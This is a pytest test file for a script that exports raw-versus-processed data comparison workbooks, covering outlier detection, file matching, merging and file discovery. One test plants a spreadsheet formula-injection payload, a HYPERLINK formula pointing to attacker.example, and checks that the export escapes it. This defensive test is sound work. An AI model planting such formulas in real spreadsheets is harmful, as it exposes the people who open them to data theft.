"""Tests for export_comparison_sheets helpers and export_comparisons discovery."""

from pathlib import Path
from unittest.mock import patch

import numpy as np
import pandas as pd
import pytest
from openpyxl import Workbook, load_workbook

from scripts import batch_correction

from scripts.export_comparison_sheets import (
    OCCURRENCE_COL,
    TIME_COL,
    _process_single_file,
    add_outlier_flags,
    detect_outliers_series,
    export_comparisons,
    find_matching_raw_file,
    load_processed_file,
    load_raw_file,
    merge_dataframes,
)


def test_detect_outliers_series_basic():
    """Test detecting an obvious outlier."""
    values = pd.Series([1.0, 1.1, 0.9, 1.0, 100.0, 1.2, 0.8, 1.0, 1.1, 0.9])
    outliers = detect_outliers_series(values, window_size=5, threshold=3.0)
    assert outliers == [4]


def test_detect_outliers_series_short():
    """Test with a series shorter than window_size."""
    values = pd.Series([1.0, 100.0, 1.0])
    outliers = detect_outliers_series(values, window_size=5, threshold=3.0)
    assert outliers == []


def test_detect_outliers_series_flat():
    """Test with a flat series (zero MAD)."""
    values = pd.Series([1.0, 1.0, 1.0, 1.0, 1.0, 100.0, 1.0, 1.0, 1.0, 1.0])
    outliers = detect_outliers_series(values, window_size=5, threshold=3.0)
    assert outliers == [5]


def test_detect_outliers_series_with_nans():
    """Test handling of NaNs."""
    values = pd.Series([1.0, 1.1, np.nan, 1.0, 100.0, 1.2, np.nan, 1.0, 1.1, 0.9])
    outliers = detect_outliers_series(values, window_size=3, threshold=3.0)
    assert outliers == [4]


@patch("scripts.export_comparison_sheets.os.path.isfile")
def test_find_matching_raw_file_series_format(mock_isfile):
    """Test matching 'Series26_File01_Processed.xlsx' format."""
    mock_isfile.return_value = True
    result = find_matching_raw_file("Series26_File01_Processed.xlsx")
    assert result is not None
    assert "S26_Y01.txt" in result


@patch("scripts.export_comparison_sheets.os.listdir")
def test_find_matching_raw_file_year_format(mock_listdir):
    """Test matching 'Year_1995 (Y01)_Data.xlsx' format."""
    mock_listdir.return_value = ["S26_Y01.txt", "S26_Y02.txt"]
    result = find_matching_raw_file("Year_1995 (Y01)_Data.xlsx")
    assert result is not None
    assert "S26_Y01.txt" in result


def test_find_matching_raw_file_no_match():
    """Test when filename matches no known pattern."""
    result = find_matching_raw_file("Unknown_Format.xlsx")
    assert result is None


def test_process_single_file_escapes_malicious_comment(tmp_path, monkeypatch):
    """Comparison export must sanitize attacker-controlled cells from the processed file."""
    raw_dir = tmp_path / "raw"
    output_dir = tmp_path / "output"
    comparison_dir = output_dir / "comparisons"
    raw_dir.mkdir()
    output_dir.mkdir()
    comparison_dir.mkdir()

    raw_file = raw_dir / "S26_Y01.txt"
    raw_file.write_text("1 10\n2 20\n3 30\n", encoding="utf-8")

    proc_file = output_dir / "Year_1995 (Y01)_Data.xlsx"
    payload = '=HYPERLINK("http://attacker.example/collect","click")'

    wb = Workbook()
    ws = wb.active
    ws["A1"] = "Time (Seconds)"
    ws["B1"] = "Processed_Value"
    ws["C1"] = "Comment"
    for row, (t, v) in enumerate([(1, 10), (2, 20), (3, 30)], start=2):
        ws.cell(row=row, column=1, value=t)
        ws.cell(row=row, column=2, value=v)
        c = ws.cell(row=row, column=3, value=payload)
        c.data_type = "s"
    wb.save(proc_file)

    monkeypatch.setattr("scripts.export_comparison_sheets.RAW_DATA_DIR", str(raw_dir))
    monkeypatch.setattr("scripts.export_comparison_sheets.OUTPUT_DIR", str(output_dir))
    monkeypatch.setattr(
        "scripts.export_comparison_sheets.COMPARISON_DIR", str(comparison_dir)
    )

    _process_single_file(str(proc_file))

    out_file = comparison_dir / "Year_1995 (Y01)_Data_comparison.xlsx"
    assert out_file.exists()

    result_wb = pd.read_excel(out_file, engine="openpyxl")
    assert result_wb["Comment"].iloc[0] == "'" + payload


def test_main_mode_headerless_workbook_round_trip(tmp_path, monkeypatch):
    raw_dir = tmp_path / "raw"
    output_dir = tmp_path / "output"
    comparison_dir = output_dir / "comparisons"
    raw_dir.mkdir()
    output_dir.mkdir()
    comparison_dir.mkdir()

    values = [1.0, 1.02, 0.98, 1.01, 1.03, 100.0, 0.97, 1.04, 0.99, 1.0]
    raw_path = raw_dir / "S26_Y01.txt"
    raw_path.write_text(
        "\n".join(f"{time} {value}" for time, value in enumerate(values)),
        encoding="utf-8",
    )

    batch_correction._process_single_file(
        26, 1995, 1, str(raw_path), {}, str(output_dir), False
    )

    proc_path = output_dir / "Year_1995 (Y01)_Data.xlsx"
    workbook = load_workbook(proc_path, read_only=True, data_only=True)
    first_cell = workbook.active["A1"].value
    workbook.close()
    assert isinstance(first_cell, (int, float))

    monkeypatch.setattr("scripts.export_comparison_sheets.RAW_DATA_DIR", str(raw_dir))
    monkeypatch.setattr("scripts.export_comparison_sheets.OUTPUT_DIR", str(output_dir))
    monkeypatch.setattr(
        "scripts.export_comparison_sheets.COMPARISON_DIR", str(comparison_dir)
    )
    monkeypatch.delattr(
        "scripts.export_comparison_sheets._find_year_file_match._cache",
        raising=False,
    )

    processed = load_processed_file(str(proc_path))
    assert len(processed) == 10
    assert processed.columns.tolist() == ["Time (Seconds)", "Value2"]
    assert processed.iloc[0, 0] == 0

    _process_single_file(str(proc_path))

    comparison_path = comparison_dir / "Year_1995 (Y01)_Data_comparison.xlsx"
    comparison = pd.read_excel(comparison_path, engine="openpyxl")
    assert len(comparison) == 10
    assert comparison["Time (Seconds)"].tolist() == list(range(10))
    assert comparison["Value2_raw"].tolist() == pytest.approx(values)
    flagged_times = comparison.loc[comparison["Outlier_Flag"], "Time (Seconds)"]
    assert flagged_times.tolist() == [5]


def test_add_outlier_flags_maps_by_time_not_position():
    times = list(range(9, -1, -1))
    raw_values = [1.0, 1.01, 0.99, 1.02, 100.0, 0.98, 1.03, 0.97, 1.0, 1.01]
    raw_df = pd.DataFrame({TIME_COL: times, "Value2": raw_values})
    processed_df = pd.DataFrame({TIME_COL: times, "Value2": [1.0] * 10})

    merged = merge_dataframes(raw_df, processed_df)
    flagged = add_outlier_flags(merged, raw_df)

    flagged_times = flagged.loc[flagged["Outlier_Flag"], TIME_COL]
    assert flagged_times.tolist() == [5]


def test_merge_pairs_missing_and_duplicate_times_by_occurrence():
    raw = pd.DataFrame(
        {TIME_COL: [np.nan, 1, np.nan, 1, np.nan], "Value2": [10, 20, 11, 21, 12]}
    )
    processed = pd.DataFrame(
        {TIME_COL: [1, np.nan, 1, np.nan], "Value2": [200, 100, 210, 110]}
    )

    merged = merge_dataframes(raw, processed)
    paired = merged.set_index("Value2_raw")["Value2_processed"].sort_index()

    assert paired.index.tolist() == [10, 11, 12, 20, 21]
    assert paired.dropna().to_dict() == {10: 100, 11: 110, 20: 200, 21: 210}


def test_real_data_round_trip_has_no_cross_product(tmp_path, monkeypatch):
    raw_dir = tmp_path / "raw"
    output_dir = tmp_path / "output"
    comparison_dir = output_dir / "comparisons"
    raw_dir.mkdir()
    output_dir.mkdir()
    comparison_dir.mkdir()

    raw_path = raw_dir / "S26_Y01.txt"
    source_path = Path(__file__).resolve().parents[2] / "data" / raw_path.name
    raw_path.write_bytes(source_path.read_bytes())

    batch_correction._process_single_file(
        26, 1995, 1, str(raw_path), {}, str(output_dir), False
    )

    proc_path = output_dir / "Year_1995 (Y01)_Data.xlsx"
    monkeypatch.setattr("scripts.export_comparison_sheets.RAW_DATA_DIR", str(raw_dir))
    monkeypatch.setattr("scripts.export_comparison_sheets.OUTPUT_DIR", str(output_dir))
    monkeypatch.setattr(
        "scripts.export_comparison_sheets.COMPARISON_DIR", str(comparison_dir)
    )
    monkeypatch.delattr(
        "scripts.export_comparison_sheets._find_year_file_match._cache",
        raising=False,
    )

    _process_single_file(str(proc_path))

    comparison_path = comparison_dir / "Year_1995 (Y01)_Data_comparison.xlsx"
    comparison = pd.read_excel(comparison_path, engine="openpyxl")
    raw_values = load_raw_file(str(raw_path))["Value3"]

    assert len(comparison) == 288
    assert comparison["Outlier_Flag"].sum() == len(detect_outliers_series(raw_values))
    assert OCCURRENCE_COL not in comparison.columns


def test_duplicate_times_flag_only_the_outlier_sample():
    times = [0, 0, 0, 0, 0, 1, 1, 1, 1, 1]
    values = [1.0, 1.02, 100.0, 1.01, 1.03, 0.97, 1.04, 0.99, 1.0, 1.01]
    raw_df = pd.DataFrame({TIME_COL: times, "Value2": values})
    processed_df = pd.DataFrame({TIME_COL: times, "Value2": values})

    merged = merge_dataframes(raw_df, processed_df)
    flagged = add_outlier_flags(merged, raw_df)
    flagged_rows = flagged.loc[flagged["Outlier_Flag"]]

    assert len(merged) == 10
    assert len(flagged_rows) == 1
    assert flagged_rows[TIME_COL].tolist() == [0]
    assert flagged_rows[OCCURRENCE_COL].tolist() == [2]


@pytest.mark.parametrize(
    "header",
    [[TIME_COL, "Value2"], ["Value2", TIME_COL]],
)
def test_load_processed_file_with_header_row(tmp_path, header):
    proc_path = tmp_path / "headered.xlsx"
    workbook = Workbook()
    worksheet = workbook.active
    worksheet.append(header)
    for time_value, value in [(0, 1.25), (1, 1.5)]:
        row_values = {TIME_COL: time_value, "Value2": value}
        worksheet.append([row_values[column] for column in header])
    workbook.save(proc_path)

    processed = load_processed_file(str(proc_path))

    assert processed.columns.tolist() == header
    assert len(processed) == 2
    assert pd.api.types.is_numeric_dtype(processed[TIME_COL])
    assert pd.api.types.is_numeric_dtype(processed["Value2"])


def test_load_processed_file_empty_workbook(tmp_path):
    proc_path = tmp_path / "empty.xlsx"
    Workbook().save(proc_path)

    processed = load_processed_file(str(proc_path))

    assert isinstance(processed, pd.DataFrame)
    assert processed.empty


def _mock_output_dir(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> tuple[Path, list[str]]:
    """Point OUTPUT_DIR at a fresh tmp dir and capture _process_single_file calls."""
    output_dir = tmp_path / "output"
    output_dir.mkdir()

    calls = []

    def mock_process_single_file(filepath: str) -> None:
        calls.append(filepath)

    monkeypatch.setattr("scripts.export_comparison_sheets.OUTPUT_DIR", str(output_dir))
    monkeypatch.setattr(
        "scripts.export_comparison_sheets._process_single_file",
        mock_process_single_file,
    )
    return output_dir, calls


def test_export_comparisons(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Test export_comparisons correctly discovers and processes .xlsx files in OUTPUT_DIR."""
    output_dir, calls = _mock_output_dir(tmp_path, monkeypatch)

    (output_dir / "file1.xlsx").touch()
    (output_dir / "file2.xlsx").touch()
    (output_dir / "ignore.txt").touch()

    export_comparisons()

    assert len(calls) == 2
    assert any("file1.xlsx" in c for c in calls)
    assert any("file2.xlsx" in c for c in calls)


def test_export_skips_hidden_lock(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """export_comparisons must ignore dot-prefixed and Excel lock (~$) files."""
    output_dir, calls = _mock_output_dir(tmp_path, monkeypatch)

    (output_dir / "file1.xlsx").touch()
    (output_dir / "._a.xlsx").touch()
    (output_dir / "~$b.xlsx").touch()
    (output_dir / "Seatek_Analysis_Summary.xlsx").touch()

    export_comparisons()

    assert len(calls) == 1
    assert calls[0].endswith("file1.xlsx")


def test_export_accepts_uppercase_ext(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """export_comparisons discovers uppercase .XLSX like glob's case-insensitive match."""
    output_dir, calls = _mock_output_dir(tmp_path, monkeypatch)

    (output_dir / "Report.XLSX").touch()

    export_comparisons()

    assert len(calls) == 1
    assert calls[0].endswith("Report.XLSX")
